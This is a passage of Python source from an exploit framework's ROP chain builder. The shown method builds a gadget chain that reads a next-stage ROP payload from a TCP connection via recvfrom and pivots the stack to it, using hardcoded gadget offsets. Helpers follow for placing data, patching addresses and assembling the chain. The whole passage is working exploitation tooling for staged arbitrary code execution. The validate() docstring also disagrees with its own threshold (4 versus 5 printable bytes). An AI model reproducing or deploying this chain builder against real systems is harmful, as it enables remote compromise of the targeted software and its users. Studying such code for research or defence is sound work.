        """Read next ROP chain from TCP and pivot to it.
        dest: address to read the new chain into (and pivot to).
        pre_sleep_us: microseconds to sleep before read(), giving TCP time
            to reassemble multi-segment chains (0 = no sleep).
        Emits code + data; call AFTER all other code, BEFORE r.build().
        Returns nothing — this is a terminal sequence (never returns)."""
        if conn_fd_loc is None:
            conn_fd_loc = self.N + N_OFF_CONN_FD

        if pre_sleep_us:
            self.sleep(pre_sleep_us)

        # memcpy conn_fd → read's fd slot
        self.align()
        mcpy_dst = self.pos() + 8
        self.pop_rdi(0)
        self.pop_rsi(conn_fd_loc)
        self.pop_rdx(8)
        self.call_n(N_PLT_MEMCPY)

        # recvfrom(conn_fd, dest, size, MSG_WAITALL, NULL, NULL)
        # MSG_WAITALL ensures the kernel waits for ALL bytes — no partial reads.
        # R8=NULL via JOP (pop rbx=0, mov r8,rbx, call r14 eats return addr).
        MSG_WAITALL = 0x40
        LK_MOV_R8_RBX_CALL_R14 = 0x2BEBE
        SYS_RECVFROM = 0x1D
        LK_CLEAN_SYSCALL = 0x3D7

        self.align()
        self.qw(self.LK_base + LK_POP_RBX_R14)
        self.qw(0)                                # rbx = 0 → R8 = NULL
        self.qw(self._lc(LC_POP_RDI))            # r14 = trash eater
        self.qw(self.LK_base + LK_MOV_R8_RBX_CALL_R14)

        self.pop_rax(SYS_RECVFROM)
        rd_fd = self.target()
        self.pop_rdi(0)                           # fd (patched by memcpy)
        rsi_recv = self.pos() + 8
        self.pop_rsi(0)                           # buf = dest (patched)
        self.pop_rdx(size)                        # len
        self.pop_rcx(MSG_WAITALL)                 # flags → R10
        self.qw(self.LK_base + LK_CLEAN_SYSCALL) # mov r10,rcx; syscall; ret

        # pivot to new chain (dest has [+0x38]=new_rsp from wrap())
        pivot_slot = self.pos() + 8
        self.pop_rdi(0)
        self.pivot()

        # patch forward references
        self.set(mcpy_dst, self.addr(rd_fd))
        self.set(rsi_recv, dest)
        self.set(pivot_slot, dest)
        self._has_ending = True

    def store_slot(self):
        off = self.pos() + 8
        self.pop_rdi(0); self.store()
        return off

    def target(self):
        return self.pos() + 8

    def link(self, s, t):
        self._links.append((s, t))

    def place(self, data):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos()
        self.buf += data
        while self.pos() % 8: self.buf += b'\x00'
        return off

    def place_qw(self, v):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos(); self.qw(v); return off

    def zeros(self, n):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos(); self.buf += b'\x00' * n
        while self.pos() % 8: self.buf += b'\x00'
        return off

    def set(self, off, v):
        struct.pack_into('<Q', self.buf, off, v & 0xFFFFFFFFFFFFFFFF)

    def validate(self):
        """Check that the first few qwords look like code addresses, not data.
        Catches the common bug of placing string data before ROP gadgets.
        Only flags values where >=4 of the 8 bytes are printable ASCII."""
        if len(self.buf) < 16:
            return
        for i in range(min(4, len(self.buf) // 8)):
            qw = struct.unpack_from('<Q', self.buf, i * 8)[0]
            if qw == 0:
                continue
            chunk = self.buf[i*8:i*8+8]
            n_printable = sum(1 for b in chunk if 0x20 <= b <= 0x7E)
            if n_printable >= 5:
                raise ValueError(
                    f'Chain validation: qword {i} at offset 0x{i*8:x} looks like '
                    f'ASCII data ({chunk!r}), not a gadget. '
                    f'Did you place() data before ROP code?')

    def build(self, auto_ending=True):
        if auto_ending and not self._has_ending:
            self.exit_thread_clean()
        for s, t in self._links:
            struct.pack_into('<Q', self.buf, s, self.addr(t))
        self.validate()
        return bytes(self.buf)
